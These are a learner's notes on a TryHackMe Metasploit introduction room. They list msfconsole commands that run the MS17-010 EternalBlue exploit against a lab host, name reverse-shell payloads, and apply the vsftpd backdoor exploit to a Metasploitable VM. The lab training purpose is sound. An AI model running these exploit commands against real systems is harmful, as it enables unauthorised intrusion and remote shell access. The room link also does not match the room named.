# TryHackMe: Metasploit: Introduction

**Room:** https://tryhackme.com/room/nmap01

**Goal:** Learn Metasploit Framework fundamentals; module categories, msfconsole workflow, payload types, and session management, using the MS17-010 (EternalBlue) walkthrough as the worked example.

**Commands used:**
```
msfconsole
search ms17-010
use exploit/windows/smb/ms17_010_eternalblue
show options
set RHOSTS 10.10.165.39
exploit
sessions
sessions -i 2
```

**Output:** Walked the standard Metasploit flow which is search - use - show options - set RHOSTS - exploit - sessions, resulting in a Meterpreter session on the demo target. Confirmed the difference between single payloads (e.g. `generic/shell_reverse_tcp`) and staged payloads (e.g. `windows/x64/shell/reverse_tcp`).

**Screenshot:** 
![Room completed](../findings/thm-rooms/metasploit-introduction.png)

**What I learned:**
- Vulnerability / exploit / payload are three distinct concepts: the flaw, the code that triggers it, and what runs afterward.
- `show options`, `info`, and `search` are the core commands for picking and configuring a module before ever touching `exploit`.
- `setg`/`unsetg` persist values across modules, useful when testing several exploits against the same target.
- Exploit "rank" (Excellent/Great/Good/etc.) is a reliability indicator, not a guarantee, `check` can verify viability before firing.

### How this shows up in my lab
- This is the exact workflow I used for Task 3 against Metasploitable 2 (`192.168.98.133`): `search`, `use exploit/unix/ftp/vsftpd_234_backdoor`, `set RHOSTS 192.168.98.133`, `exploit`, then `sessions` to confirm access before proving it with `id`/`hostname`.